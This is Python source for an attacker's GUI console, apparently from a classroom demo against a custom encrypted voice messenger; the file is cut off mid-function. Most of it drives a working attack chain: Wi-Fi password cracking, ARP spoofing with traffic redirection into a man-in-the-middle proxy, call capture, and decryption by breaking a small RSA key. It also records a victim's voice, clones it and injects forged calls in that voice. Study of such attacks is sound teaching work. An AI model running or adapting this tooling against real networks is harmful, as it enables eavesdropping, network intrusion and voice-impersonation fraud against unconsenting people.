# hacker_app.py
# LAPTOP C - the attacker's console (a window, not a command line).
#
# This is "Eve". It runs a real man-in-the-middle attack on the Secure Voice
# Messenger WITHOUT Laptop A ever being told about C:
#
#   1. Scan the Wi-Fi for the other laptops.
#   2. Pick the victim SENDER (A) and the victim RECEIVER (B).
#   3. "Get in the middle": C poisons A's and B's ARP tables (arp_mitm.py), so A's
#      traffic - still addressed to B's real IP - is diverted to C and relayed on.
#   4. Watch the live call appear in the feed:
#         PASSIVE  -> we record only AES static (until we break the tiny RSA key).
#         ACTIVE   -> corrupt the audio; B can't tell (this build has no HMAC).
#
# If the hotspot blocks ARP spoofing (some do), use "Localhost lab" for a
# guaranteed, identical-looking demo on this one laptop.
#
# Run (in an Administrator terminal):   python hacker_app.py
#
# Same threading idea as app.py: slow jobs run in background threads and drop
# "events" into a queue; the window reads that queue every 100 ms.

import os
import sys
import math
import struct
import threading
import queue
import time

import customtkinter as ctk

import config
import network
import arp_mitm
import wifi_crack
import wifi_hashcat
import decrypt_call
import voice_clone
from mitm_core import MitmProxy
from audio import play_audio, load_wav, record_audio, save_wav

# The 20s sample of A's real voice (re-record it with the "Record A's voice" button
# to clone a different person); and the fake clip we synthesise from it.
SAMPLE_PATH = os.path.join(config.BASE_DIR, "a_sample.wav")
FAKE_PATH = os.path.join(config.BASE_DIR, "fake.wav")


# ===================================================================
# Shared state
# ===================================================================
events = queue.Queue()

selected_a = None            # victim SENDER ip
selected_b = None            # victim RECEIVER ip
known_hosts = {}             # ip -> mac, as discovered by the scan

attack_active = False        # False = passive (eavesdrop), True = active (take over as A)
mode = None                  # None / "real" / "local"

spoofer = None               # arp_mitm.ArpSpoofer
redirect = None              # arp_mitm.TransparentRedirect
proxy = None                 # mitm_core.MitmProxy
wifi_stop = threading.Event()  # set by the Stop button to abort Wi-Fi cracking

MY_IP = arp_mitm.get_my_ip()
_original_port = config.PORT # saved so localhost lab can restore it


# ===================================================================
# Callbacks handed to the proxy - they ONLY put events in the queue
# ===================================================================
def on_log(text):
    events.put(("log", text))


def on_capture(kind, data, description, noise_path=None):
    events.put(("capture", kind, bytes(data), description, noise_path))


def get_attack_mode():
    return attack_active


def gui_clone_audio():
    # The cloned voice to play to B in active mode: the .wav in the "Impersonate A"
    # box (made earlier with voice_clone.py), or fake.wav next to the program.
    path = inject_entry.get().strip() or os.path.join(config.BASE_DIR, "fake.wav")
    return load_wav(path)


def start_thread(job, args=()):
    threading.Thread(target=job, args=args, daemon=True).start()


# ===================================================================
# Background jobs
# ===================================================================
def wifi_list_job():
    on_log("Listing nearby Wi-Fi networks ...")
    names = wifi_crack.list_networks()
    if names:
        on_log("Nearby networks: " + ", ".join(names))
    else:
        on_log("No Wi-Fi networks found (is the Wi-Fi adapter on?).")


def crack_job(ssid, passwords):
    wifi_stop.clear()
    found = wifi_crack.crack(ssid, passwords, on_log=on_log,
                             should_stop=wifi_stop.is_set)
    events.put(("wifi_done", found))


def hashcat_job():
    # The offline "serious" crack: hashcat brute-forces its own example WPA2
    # handshake (adapter-free, always finds "hashcat" in the word list).
    try:
        found = wifi_hashcat.demo_offline_crack(on_log=on_log)
    except Exception as error:
        on_log("hashcat demo failed: " + str(error))
        found = None
    events.put(("hashcat_done", found))


def scan_job():
    on_log("Scanning the local network for other devices ...")
    try:
        arp_mitm.scan_network(on_host=lambda h: events.put(("host", h)), timeout=3)
        events.put(("scan_done", None))
    except Exception as error:
        on_log("Scan failed: " + str(error))
        events.put(("scan_done", str(error)))


def preflight_job(ip_a, ip_b):
    on_log("Pre-flight: checking whether A and B are reachable at Layer 2 ...")
    ok, message = arp_mitm.preflight_check(ip_a, ip_b)
    events.put(("preflight", ok, message))


def start_real_job(ip_a, ip_b):
    global spoofer, redirect, proxy, mode
    try:
        on_log("Intercepting: placing this laptop between A and B (ARP spoof + transparent proxy) ...")
        # 1. The hidden local proxy that will relay to the REAL B.
        proxy = MitmProxy(receiver_ip=ip_b,
                          forward_port=config.PORT,
                          listen_port=arp_mitm.PROXY_PORT,
                          on_log=on_log, on_capture=on_capture,
                          get_attack_mode=get_attack_mode,
                          get_clone_audio=gui_clone_audio)
        start_thread(proxy.serve_forever)
        time.sleep(0.3)

        # 2. WinDivert redirect: hijacked A->B traffic -> our local proxy.
        redirect = arp_mitm.TransparentRedirect(c_ip=MY_IP, b_ip=ip_b,
                                                victim_port=config.PORT,
                                                on_log=on_log)
        redirect.start()
        time.sleep(0.3)

        # 3. ARP spoof both victims so their traffic actually comes to us.
        spoofer = arp_mitm.ArpSpoofer(ip_a=ip_a, ip_b=ip_b, on_log=on_log)
        spoofer.start()

        mode = "real"
        events.put(("started", "real"))
        on_log("You are now the man-in-the-middle. Waiting for A to place a call ...")
    except Exception as error:
        on_log("Could not start the attack: " + str(error))
        _teardown()
        events.put(("start_failed", str(error)))


def start_direct_job(ip_b):
    # 3-laptop interception WITHOUT ARP/WinDivert, for a controlled demo that works
    # on ANY network (classroom hotspots included). Laptop A is pointed at C's IP
    # directly; C's proxy relays to the REAL B. The capture / tamper / hold / decrypt
    # are the SAME real MitmProxy as the ARP path - only the "get in the middle" step
    # is pre-arranged instead of silently forced with ARP spoofing. Say so in the
    # write-up: the interception is real, only the insertion is configured.
    global proxy, mode
    try:
        on_log("Intercepting: starting the proxy so A's call flows through this laptop to B ...")
        proxy = MitmProxy(receiver_ip=ip_b,
                          forward_port=config.PORT,     # forward on to the real B
                          listen_port=config.PORT,      # A dials C on this same port
                          on_log=on_log, on_capture=on_capture,
                          get_attack_mode=get_attack_mode,
                          get_clone_audio=gui_clone_audio)
        start_thread(proxy.serve_forever)
        mode = "real"                                   # reuse the real-mode UI + Stop
        events.put(("started", "real"))
        on_log("Direct proxy up on port " + str(config.PORT) + " -> forwarding to B "
               + ip_b + ".")
        on_log("On Laptop A, type THIS laptop's IP (" + MY_IP + ") as 'Their IP' and "
               "Call. Passive (record + Break RSA) and Active (take over as A) both work for real.")
    except Exception as error:
        on_log("Could not start the direct proxy: " + str(error))
        _teardown()
        events.put(("start_failed", str(error)))


def make_test_tone(seconds, freq=440):
    # A short fake "voice" (a beep) so the lab needs no microphone. A different freq
    # gives an obviously different-sounding clip (used as C's "clone" in the lab).
    samples = []
    for i in range(config.SAMPLE_RATE * seconds):
        samples.append(int(8000 * math.sin(2 * math.pi * freq * i / config.SAMPLE_RATE)))
    return struct.pack("<" + str(len(samples)) + "h", *samples)


def local_lab_job():
    # A guaranteed, network-free rehearsal: A, B and C all on this one laptop.
    #   B listens on 12371,  C (proxy) on 12372,  A calls 12372.
    global proxy, mode
    B_PORT, C_PORT = 12371, 12372
    received = []            # frames B decoded (its on_frame callback)
    mode = "local"
    events.put(("started", "local"))
    try:
        # Start receiver B (auto-answers calls, collects decoded frames).
        config.PORT = B_PORT
        start_thread(lambda: network.listen_for_calls(
            on_call_start=lambda ip: None,
            on_frame=received.append,
            on_call_end=lambda ip: None,
            log=lambda text: None))
        on_log("Localhost lab: receiver B started on port " + str(B_PORT) + " (generating RSA keys ...)")
        time.sleep(1.8)

        # C's "clone" for the lab: a DIFFERENT tone (880 Hz) so the takeover is obvious
        # without needing a real XTTS fake.wav.
        clone_tone = make_test_tone(3, freq=880)

        # Start our proxy pointing at B.
        proxy = MitmProxy(receiver_ip="127.0.0.1", forward_port=B_PORT, listen_port=C_PORT,
                          on_log=on_log, on_capture=on_capture,
                          get_attack_mode=lambda: _lab_attack[0],
                          get_clone_audio=lambda: clone_tone)
        start_thread(proxy.serve_forever)
        time.sleep(0.6)

        # A "call" = a tone split into ~0.5s frames, streamed to C (= config.PORT).
        tone = make_test_tone(4)
        frame_bytes = config.FRAME_CHUNKS * config.CHUNK * config.SAMPLE_WIDTH
        frames = [tone[i:i + frame_bytes] for i in range(0, len(tone), frame_bytes)]
        config.PORT = C_PORT                 # A calls C (it thinks C is the receiver)

        # Pace frames ~0.5s apart so the call is live long enough (real mic frames
        # arrive this slowly; run_call would otherwise send a plain list instantly).
        def _paced(frame_list):
            for one in frame_list:
                yield one
                time.sleep(0.5)

        # Run 1: PASSIVE - C just relays; B hears the real tone (C only saw static).
        on_log("")
        on_log("===== Localhost lab, run 1: PASSIVE (eavesdrop only) =====")
        _lab_attack[0] = False
        received.clear()
        network.run_call("127.0.0.1", frames, log=lambda text: None)
        time.sleep(1.0)
        intact = (b"".join(received) == b"".join(frames))
        on_log("B received " + str(len(received)) + " frames; audio INTACT: " + str(intact)
               + "  (AES held - C only saw static; use Break RSA to hear it).")

        # Run 2: ACTIVE - C blocks A and streams ITS OWN (880 Hz) clip to B as A.
        on_log("")
        on_log("===== Localhost lab, run 2: ACTIVE (block A, take over the call) =====")
        _lab_attack[0] = True
        received.clear()
        network.run_call("127.0.0.1", _paced(frames), log=lambda text: None)
        time.sleep(1.0)
        got = b"".join(received)
        took_over = (len(got) > 0 and got != b"".join(frames)
                     and got in (clone_tone * 4))   # B heard our clone, never A's tone
        on_log("B received " + str(len(received)) + " frames; TOOK OVER as A: " + str(took_over)
               + "  (no HMAC - B played our clone believing it was A; A was blocked).")

        on_log("")
        on_log("Localhost lab finished. Captured files are in the 'captured' folder - "
               "ready for the RSA break + decrypt step.")
    except Exception as error:
        on_log("Localhost lab error: " + str(error))
    finally:
        if proxy:
            proxy.stop()
            proxy = None
        config.PORT = _original_port
        mode = None
        events.put(("stopped", "local"))


_lab_attack = [False]        # tiny mutable holder for the lab's attack toggle


def _teardown():
    global spoofer, redirect, proxy, mode
    if spoofer:
        try:
            spoofer.stop()
        except Exception:
            pass
        spoofer = None
    if redirect:
        try:
            redirect.stop()
        except Exception:
            pass
        redirect = None
    if proxy:
        try:
            proxy.stop()
        except Exception:
            pass
        proxy = None
    mode = None


def stop_job():
    on_log("Stopping the attack and restoring the victims' ARP caches ...")
    _teardown()
    events.put(("stopped", "real"))


def decrypt_job():
    # Break the tiny RSA key (yafu) for the newest captured call, then decrypt it.
    stamp = decrypt_call.latest_stamp()
    if not stamp:
        on_log("No captured call yet - run an interception or the localhost lab first.")
        events.put(("decrypt_done", None))
        return
    try:
        on_log("Decrypting the captured call: breaking B's tiny RSA key with yafu to get the "
               "AES key, then unlocking the recorded audio ...")
        out = decrypt_call.decrypt_stamp(stamp, on_log=on_log)
        # Show the green "hear A's real voice" card RIGHT NOW - the call is already
        # decrypted. The transcript below is optional and may be slow (it downloads a
        # model on first use), so it must not block the payoff.
        events.put(("decrypted", out))
        # Speech-to-text: read out what A actually said (non-fatal if unavailable).
        try:
            from transcribe import transcribe
            on_log("Transcript of the call:  " + transcribe(out, on_log=on_log))
        except Exception as error:
            on_log("(speech-to-text skipped: " + str(error) + ")")
    except Exception as error:
        on_log("Decrypt failed: " + str(error))
        events.put(("decrypt_done", None))


# ===================================================================
# Button actions (main thread)
# ===================================================================
def on_wifi_scan_click():
    start_thread(wifi_list_job)


def on_crack_click():
    ssid = ssid_entry.get().strip()
    if not ssid:
        on_log("Type the Wi-Fi name (SSID) you are allowed to test first.")
        return
    passwords = wifi_crack._parse_passwords(pw_textbox.get("1.0", "end"))
    if not passwords:
        on_log("Add some candidate passwords (one per line, 8-63 characters).")
        return
    crack_button.configure(state="disabled", text="Cracking ...")
    wifi_stop_button.configure(state="normal")
    start_thread(crack_job, (ssid, passwords))


def on_crack_stop_click():
    wifi_stop.set()
    wifi_stop_button.configure(state="disabled")


def on_hashcat_click():
    hashcat_button.configure(state="disabled", text="hashcat running ...")
    start_thread(hashcat_job)


def on_scan_click():
    scan_button.configure(state="disabled", text="Scanning ...")
    for widget in hosts_list.winfo_children():
        widget.destroy()
    known_hosts.clear()
    start_thread(scan_job)


def choose_a(ip):
    global selected_a
    selected_a = ip
    refresh_target_labels()


def choose_b(ip):
    global selected_b
    selected_b = ip
    refresh_target_labels()


def on_mode_change(value):
    global attack_active
    attack_active = value.startswith("Active")
    tag = "ACTIVE - block A and speak to B in A's cloned voice; B can't tell (no HMAC)" if attack_active \
        else "PASSIVE - capture only (static); decrypt later with Break RSA"
    mode_hint.configure(text=tag, text_color=RED if attack_active else AMBER)


def on_preflight_click():
    a = a_entry.get().strip() or selected_a
    b = b_entry.get().strip() or selected_b
    if not a or not b:
        on_log("Pick or type both victim A and victim B first.")
        return
    start_thread(preflight_job, (a, b))


def on_start_click():
    a = a_entry.get().strip() or selected_a
    b = b_entry.get().strip() or selected_b
    if not a or not b:
        on_log("Pick or type both victim A (sender) and victim B (receiver) first.")
        return
    if a == b:
        on_log("A and B must be two different devices.")
        return
    if a == MY_IP or b == MY_IP:
        on_log("A and B must be the OTHER laptops, not this attacker (" + MY_IP + ").")
        return
    start_button.configure(state="disabled", text="Getting in the middle ...")
    start_thread(start_real_job, (a, b))


def on_direct_click():
    # 3-laptop demo with C placed in the path by configuration (A dials C). No ARP.
    b = b_entry.get().strip() or selected_b
    if not b:
        on_log("Type victim B (the receiver) IP first - the proxy forwards to it.")
        return
    if b == MY_IP:
        on_log("B must be the OTHER receiver laptop, not this attacker (" + MY_IP + ").")
        return
    start_button.configure(state="disabled")
    direct_button.configure(state="disabled", text="Proxy running ...")
    start_thread(start_direct_job, (b,))


def on_stop_click():
    stop_button.configure(state="disabled")
    start_thread(stop_job)


def on_lab_click():
    if mode is not None:
        on_log("Stop the current attack before running the localhost lab.")
        return
    lab_button.configure(state="disabled", text="Lab running ...")
    start_thread(local_lab_job)


def on_decrypt_click():
    decrypt_button.configure(state="disabled", text="Breaking RSA with yafu ...")
    start_thread(decrypt_job)


def inject_job(b_ip, wav_path):
    # Call B and stream a pre-made cloned-voice clip. With no HMAC, B accepts it.
    try:
        audio = load_wav(wav_path)
    except Exception as error:
        on_log("Cannot load the cloned clip (" + wav_path + "): " + str(error))
        events.put(("inject_done", None))
        return
    frame_bytes = config.FRAME_CHUNKS * config.CHUNK * config.SAMPLE_WIDTH
    frames = [audio[i:i + frame_bytes] for i in range(0, len(audio), frame_bytes)]
    try:
        on_log("Calling B (" + b_ip + ") and streaming the cloned voice as if it were A ...")
        network.run_call(b_ip, frames, on_log)
        events.put(("injected", wav_path))
    except Exception as error:
        on_log("Injection failed: " + str(error))
        events.put(("inject_done", None))


def record_sample_job():
    # Record 20s of A speaking and save it as the clone sample. Re-run this any time
    # to clone a different voice - the next "Speak in A's voice" uses whatever is here.
    on_log("Recording 20 seconds of A's voice - speak now ...")
    try:
        save_wav(SAMPLE_PATH, record_audio(20))
        on_log("Saved the voice sample to " + SAMPLE_PATH)
    except Exception as error:
        on_log("Recording failed: " + str(error))
    events.put(("sample_done", None))


def generate_job(text):
    # Clone the saved voice sample saying `text`, into fake.wav, ready to inject.
    try:
        voice_clone.make_fake([SAMPLE_PATH], text, FAKE_PATH, on_log=on_log)
        events.put(("generated", FAKE_PATH))
    except Exception as error:
        on_log("Could not generate the cloned sentence: " + str(error))
        events.put(("generate_done", None))


def on_record_sample_click():
    record_sample_button.configure(state="disabled", text="Recording 20s ...")
    start_thread(record_sample_job)


def on_generate_click():
    text = sentence_entry.get().strip()
    if not text:
        on_log("Type the sentence you want A's voice to say first.")
        return
    if not os.path.exists(SAMPLE_PATH):
        on_log("No voice sample yet - press 'Record A's voice (20s)' first.")
        return
    generate_button.configure(state="disabled", text="Cloning A's voice ...")
    start_thread(generate_job, (text,))


def on_inject_click():
    b = b_entry.get().strip() or selected_b
    if not b:
        on_log("Pick or type victim B (the receiver) first.")
        return
    path = inject_entry.get().strip()
    if not path:
        on_log("Enter the cloned .wav path (make it first with voice_clone.py).")
        return
    inject_button.configure(state="disabled", text="Injecting ...")
    start_thread(inject_job, (b, path))


# ===================================================================
# Window updates
# ===================================================================
def refresh_target_labels():
    a_entry.delete(0, "end")
    if selected_a:
        a_entry.insert(0, selected_a)
    b_entry.delete(0, "end")
    if selected_b:
        b_entry.insert(0, selected_b)


def add_host_row(ip, mac):
    row = ctk.CTkFrame(hosts_list, fg_color=ROW_BG, corner_radius=8)
    row.pack(fill="x", pady=3, padx=2)
    label = ctk.CTkLabel(row, text=ip + "\n" + mac, text_color=TEXT, font=FONT_SMALL,
                         justify="left", anchor="w")
    label.pack(side="left", padx=(12, 6), pady=6)
    ctk.CTkButton(row, text="as B", width=52, height=28, corner_radius=6,
                  fg_color=PURPLE, hover_color="#7c3aed", font=FONT_SMALL_BOLD,
                  command=lambda: choose_b(ip)).pack(side="right", padx=(4, 10))
    ctk.CTkButton(row, text="as A", width=52, height=28, corner_radius=6,
                  fg_color=BLUE, hover_color="#2563eb", font=FONT_SMALL_BOLD,
                  command=lambda: choose_a(ip)).pack(side="right", padx=4)


def add_log(text):
    log_box.configure(state="normal")
    log_box.insert("end", time.strftime("%H:%M:%S") + "   " + text + "\n")
    log_box.see("end")
    log_box.configure(state="disabled")


# The live voice stream is hundreds of frames - we show them as ONE row whose
# counter ticks up, instead of flooding the feed with a card per frame.
_stream = {"card": None}


def _add_or_update_stream(data):
    if _stream["card"] is None:
        card = ctk.CTkFrame(feed_list, fg_color=ROW_BG, corner_radius=10)
        card.pack(fill="x", pady=4, padx=2)
        top = ctk.CTkFrame(card, fg_color="transparent")
        top.pack(fill="x", padx=12, pady=(10, 2))
        ctk.CTkLabel(top, text="  LIVE VOICE STREAM  ", height=22, corner_radius=11,
                     fg_color=RED, text_color="white", font=FONT_SMALL_BOLD).pack(side="left")
        _stream["count_label"] = ctk.CTkLabel(top, text="", text_color=TEXT_MUTED, font=FONT_SMALL)
        _stream["count_label"].pack(side="left", padx=10)
        ctk.CTkLabel(card, text="A's voice, frame by frame - AES-128 ciphertext, pure static to us "
                     "until the RSA key is broken.", text_color=TEXT_MUTED, font=FONT_SMALL,
                     justify="left", anchor="w", wraplength=440).pack(fill="x", padx=12, pady=(0, 4))
        _stream["hex_label"] = ctk.CTkLabel(card, text="", text_color="#a7f3d0", font=FONT_MONO,
                                            justify="left", anchor="w", wraplength=440)
        _stream["hex_label"].pack(fill="x", padx=12, pady=(0, 10))
        _stream["card"] = card
        _stream["count"] = 0
    _stream["count"] += 1
    _stream["count_label"].configure(
        text=str(_stream["count"]) + " frames  ·  " + str(len(data)) + " bytes each")
    _stream["hex_label"].configure(text=data[:32].hex(" ") + "  ...")


def add_capture_row(kind, data, description, noise_path):
    empty_feed_label.pack_forget()

    if kind == "frame":
        _add_or_update_stream(data)
        return

    # pubkey / sealedkey / recorded each start a fresh card (and close any open
    # stream row so the next call's stream starts clean).
    _stream["card"] = None
    label_text, accent = {
        "pubkey":    ("RSA PUBLIC KEY (tiny!)", PURPLE),
        "sealedkey": ("RSA-SEALED AES KEY", AMBER),
        "recorded":  ("CALL RECORDED", RED),
    }.get(kind, ("DATA", TEXT_MUTED))

    card = ctk.CTkFrame(feed_list, fg_color=ROW_BG, corner_radius=10)
    card.pack(fill="x", pady=4, padx=2)

    top = ctk.CTkFrame(card, fg_color="transparent")
    top.pack(fill="x", padx=12, pady=(10, 2))
    ctk.CTkLabel(top, text="  " + label_text + "  ", height=22, corner_radius=11,
                 fg_color=accent, text_color="white", font=FONT_SMALL_BOLD).pack(side="left")
    ctk.CTkLabel(top, text=str(len(data)) + " bytes", text_color=TEXT_MUTED,
                 font=FONT_SMALL).pack(side="left", padx=10)
    if kind == "recorded" and noise_path:
        ctk.CTkButton(top, text="hear the static", width=110, height=24, corner_radius=6,
                      fg_color="#3a2d3f", hover_color="#4a3a50", font=FONT_SMALL_BOLD,
                      command=lambda: start_thread(play_static, (noise_path,))).pack(side="right")

    ctk.CTkLabel(card, text=description, text_color=TEXT_MUTED, font=FONT_SMALL,
                 justify="left", anchor="w", wraplength=440).pack(fill="x", padx=12, pady=(0, 4))

    hexview = data[:32].hex(" ")
    ctk.CTkLabel(card, text=hexview + "  ...", text_color="#a7f3d0", font=FONT_MONO,
                 justify="left", anchor="w", wraplength=440).pack(fill="x", padx=12, pady=(0, 10))


def play_static(noise_path):
    try:
        play_audio(load_wav(noise_path))
    except Exception as error:
        on_log("Could not play the captured static: " + str(error))


def add_decrypted_row(wav_path):
    # A green "we broke it" card with a Play button for the recovered audio.
    empty_feed_label.pack_forget()
    _stream["card"] = None
    card = ctk.CTkFrame(feed_list, fg_color="#10211a", corner_radius=10, border_width=1, border_color=GREEN)
    card.pack(fill="x", pady=(6, 10), padx=2)
    top = ctk.CTkFrame(card, fg_color="transparent")
    top.pack(fill="x", padx=12, pady=(10, 2))
    ctk.CTkLabel(top, text="  DECRYPTED  ", height=22, corner_radius=11, fg_color=GREEN,
                 text_color="white", font=FONT_SMALL_BOLD).pack(side="left")
    ctk.CTkButton(top, text="▶  hear A's real voice", width=160, height=24, corner_radius=6,
                  fg_color="#15402a", hover_color="#1d5638", font=FONT_SMALL_BOLD,
                  command=lambda: start_thread(play_static, (wav_path,))).pack(side="right")
    ctk.CTkLabel(card, text="RSA key broken with yafu -> AES key recovered -> the whole call is "
                 "now in the clear. Encryption with a tiny key is no encryption at all.",
                 text_color="#bbf7d0", font=FONT_SMALL, justify="left", anchor="w",
                 wraplength=460).pack(fill="x", padx=14, pady=(0, 10))


def add_inject_row(wav_path):
    # An amber "forgery delivered" card with a Play button (local preview of the clip).
    empty_feed_label.pack_forget()
    _stream["card"] = None
    card = ctk.CTkFrame(feed_list, fg_color="#241c10", corner_radius=10, border_width=1, border_color=AMBER)
    card.pack(fill="x", pady=(6, 10), padx=2)
    top = ctk.CTkFrame(card, fg_color="transparent")
    top.pack(fill="x", padx=12, pady=(10, 2))
    ctk.CTkLabel(top, text="  IMPERSONATED A  ", height=22, corner_radius=11, fg_color=AMBER,
                 text_color="white", font=FONT_SMALL_BOLD).pack(side="left")
    ctk.CTkButton(top, text="▶  hear the fake clip", width=150, height=24, corner_radius=6,
                  fg_color="#3a2d10", hover_color="#4a3a16", font=FONT_SMALL_BOLD,
                  command=lambda: start_thread(play_static, (wav_path,))).pack(side="right")
    ctk.CTkLabel(card, text="Streamed a cloned-voice clip to B as a call. With no HMAC and no real "
                 "authentication, B played it as if A had spoken - a forged message B trusts.",
                 text_color="#fde68a", font=FONT_SMALL, justify="left", anchor="w",
                 wraplength=460).pack(fill="x", padx=14, pady=(0, 10))


def set_status(text, color, bg):
    status_pill.configure(text="  " + text + "  ", text_color=color, fg_color=bg)


def check_events():
    while not events.empty():
        event = events.get()
        kind = event[0]

        if kind == "log":
            add_log(event[1])

        elif kind == "host":
            host = event[1]
            if host["ip"] not in known_hosts:
                known_hosts[host["ip"]] = host["mac"]
                add_host_row(host["ip"], host["mac"])

        elif kind == "wifi_done":
            crack_button.configure(state="normal", text="Crack & join")
            wifi_stop_button.configure(state="disabled")
            if event[1]:                     # a password was found
                set_status("● ON THE WI-FI", "#bbf7d0", "#14341f")

        elif kind == "hashcat_done":
            hashcat_button.configure(state="normal", text="Offline hashcat demo  (crack a sample handshake)")
            if event[1]:
                add_log("hashcat recovered the Wi-Fi password: " + event[1])

        elif kind == "scan_done":
            scan_button.configure(state="normal", text="Scan network")
            if not known_hosts:
                add_log("No other devices answered. Check you are on the hotspot, or type the IPs by hand.")

        elif kind == "preflight":
            ok, message = event[1], event[2]
            add_log(("PRE-FLIGHT OK\n" if ok else "PRE-FLIGHT PROBLEM\n") + message)
            preflight_label.configure(
                text=("✓  Ready: ARP spoofing should work here" if ok
                      else "✗  This network blocks it - use Localhost lab"),
                text_color=(GREEN if ok else RED))

        elif kind == "started":
            if event[1] == "real":
                start_button.configure(text="Attack running")
                stop_button.configure(state="normal")
                set_status("● IN THE MIDDLE", "#fecaca", "#4c1d1d")
            else:
                set_status("● LOCALHOST LAB", "#bfdbfe", "#1e3a5f")

        elif kind == "start_failed":
            start_button.configure(state="normal", text="Start interception")
            direct_button.configure(state="normal", text="Direct proxy  (3-laptop, no ARP)")
            set_status("● Idle", TEXT_MUTED, ROW_BG)

        elif kind == "stopped":
            start_button.configure(state="normal", text="Start interception")
            direct_button.configure(state="normal", text="Direct proxy  (3-laptop, no ARP)")
            stop_button.configure(state="disabled")
            lab_button.configure(state="normal", text="Localhost lab  (safe rehearsal)")
            set_status("● Idle", TEXT_MUTED, ROW_BG)

        elif kind == "capture":
            _, ckind, data, description, noise_path = event
            add_capture_row(ckind, data, description, noise_path)

        elif kind == "decrypted":
            decrypt_button.configure(state="normal", text="Break RSA & hear the call")
            add_decrypted_row(event[1])

        elif kind == "decrypt_done":
            decrypt_button.configure(state="normal", text="Break RSA & hear the call")

        elif kind == "sample_done":
            record_sample_button.configure(state="normal", text="Record A's voice (20s)")

        elif kind == "generated":
            generate_button.configure(state="normal", text="Speak it in A's voice")
            inject_entry.delete(0, "end")
            inject_entry.insert(0, event[1])     # point the injector at the new fake.wav
            add_log("Cloned sentence ready - press 'Call B with the cloned voice' to send it.")

        elif kind == "generate_done":
            generate_button.configure(state="normal", text="Speak it in A's voice")

        elif kind == "injected":
            inject_button.configure(state="normal", text="Call B with the cloned voice")
            add_inject_row(event[1])

        elif kind == "inject_done":
            inject_button.configure(state="normal", text="Call B with the cloned voice")

    window.after(100, check_events)


# ===================================================================
# Colors and fonts (attacker theme - darker, red accent)
# ===================================================================
# Three complete looks. The hidden button in the top-right corner cycles them,
# so the SAME console can look like three different tools. Theme 0 is the original.
THEMES = [
    {   # 0 - the original: dark purple, red accent, rounded cards, controls on the left
        "appearance": "dark", "font": "Segoe UI", "mono": "Consolas",
        "radius": 14, "border_w": 1, "feed_left": False,
        "PAGE_BG": "#0b0b10", "HEADER_BG": "#15121a", "CARD_BG": "#1a1620",
        "ROW_BG": "#241c2b", "BORDER": "#3a2d3f", "TEXT": "#ececf0",
        "TEXT_MUTED": "#9a8fa6", "BLUE": "#3b82f6", "PURPLE": "#a855f7",
        "AMBER": "#f59e0b", "GREEN": "#22c55e", "RED": "#ef4444",
        "RED_HOVER": "#dc2626", "LOG_BG": "#070509", "LOG_FG": "#f9a8a8",
    },
    {   # 1 - cool "SOC dashboard": dark blue/steel, cyan accent, soft cards, feed LEFT
        "appearance": "dark", "font": "Segoe UI", "mono": "Consolas",
        "radius": 6, "border_w": 1, "feed_left": True,
        "PAGE_BG": "#071018", "HEADER_BG": "#0c1a26", "CARD_BG": "#0e1e2b",
        "ROW_BG": "#132a3a", "BORDER": "#1e3a4f", "TEXT": "#e6f1f7",
        "TEXT_MUTED": "#7fa3b8", "BLUE": "#22d3ee", "PURPLE": "#38bdf8",
        "AMBER": "#fbbf24", "GREEN": "#34d399", "RED": "#fb7185",
        "RED_HOVER": "#f43f5e", "LOG_BG": "#020a10", "LOG_FG": "#7dd3fc",
    },
    {   # 2 - light "forensics report": paper bg, serif, hard square boxes, feed LEFT
        "appearance": "light", "font": "Georgia", "mono": "Courier New",
        "radius": 0, "border_w": 2, "feed_left": True,
        "PAGE_BG": "#f1ede6", "HEADER_BG": "#ffffff", "CARD_BG": "#ffffff",
        "ROW_BG": "#efeae1", "BORDER": "#d8cfc0", "TEXT": "#2b2621",
        "TEXT_MUTED": "#7a6f60", "BLUE": "#1d4ed8", "PURPLE": "#7c3aed",
        "AMBER": "#b45309", "GREEN": "#15803d", "RED": "#b91c1c",
        "RED_HOVER": "#991b1b", "LOG_BG": "#1c1917", "LOG_FG": "#d6d3d1",
    },
]

# Remember the chosen look in a tiny file next to the script.
THEME_FILE = os.path.join(config.BASE_DIR, ".theme_hacker")


def load_theme_index():
    # The relaunch hands the chosen index to the new process in SV_THEME_HACKER; the
    # file is only a fallback so a cold start remembers the last look.
    env = os.environ.get("SV_THEME_HACKER")
    if env is not None:
        try:
            return int(env) % len(THEMES)
        except ValueError:
            pass
    try:
        return int(open(THEME_FILE).read().strip()) % len(THEMES)
    except Exception:
        return 0


def next_theme():
    # Pick the next look, then relaunch so every widget is rebuilt in it.
    nxt = (load_theme_index() + 1) % len(THEMES)
    try:
        with open(THEME_FILE, "w") as f:
            f.write(str(nxt))
    except Exception:
        pass
    # Popen (not os.execv) so a path with spaces is quoted correctly on Windows.
    # In a frozen .exe sys.argv[0] IS the exe, so drop it; from source it's the script.
    import subprocess
    args = sys.argv[1:] if getattr(sys, "frozen", False) else sys.argv
    subprocess.Popen([sys.executable] + args,
                     env=dict(os.environ, SV_THEME_HACKER=str(nxt)))
    os._exit(0)


T = THEMES[load_theme_index()]
PAGE_BG    = T["PAGE_BG"]
HEADER_BG  = T["HEADER_BG"]
CARD_BG    = T["CARD_BG"]
ROW_BG     = T["ROW_BG"]
BORDER     = T["BORDER"]
TEXT       = T["TEXT"]
TEXT_MUTED = T["TEXT_MUTED"]
BLUE       = T["BLUE"]
PURPLE     = T["PURPLE"]
AMBER      = T["AMBER"]
GREEN      = T["GREEN"]
RED        = T["RED"]
RED_HOVER  = T["RED_HOVER"]
LOG_BG     = T["LOG_BG"]
LOG_FG     = T["LOG_FG"]
RADIUS     = T["radius"]        # card/button roundness: 14 round, 6 soft, 0 square
BORDER_W   = T["border_w"]      # card border thickness
FEED_LEFT  = T["feed_left"]     # True = put the live feed in the LEFT column

ctk.set_appearance_mode(T["appearance"])

window = ctk.CTk()
window.title("MITM Console - Node C (Eve)")
window.geometry("1180x760")
window.minsize(1040, 680)
window.configure(fg_color=PAGE_BG)

FONT_TITLE      = ctk.CTkFont(T["font"], 20, "bold")
FONT_CARD_TITLE = ctk.CTkFont(T["font"], 15, "bold")
FONT_TEXT       = ctk.CTkFont(T["font"], 13)
FONT_BOLD       = ctk.CTkFont(T["font"], 13, "bold")
FONT_SMALL      = ctk.CTkFont(T["font"], 11)
FONT_SMALL_BOLD = ctk.CTkFont(T["font"], 11, "bold")
FONT_MONO       = ctk.CTkFont(T["mono"], 11)


def make_card(parent, title_text, hint_text):
    card = ctk.CTkFrame(parent, fg_color=CARD_BG, corner_radius=RADIUS, border_width=BORDER_W, border_color=BORDER)
    ctk.CTkLabel(card, text=title_text, text_color=TEXT, font=FONT_CARD_TITLE,
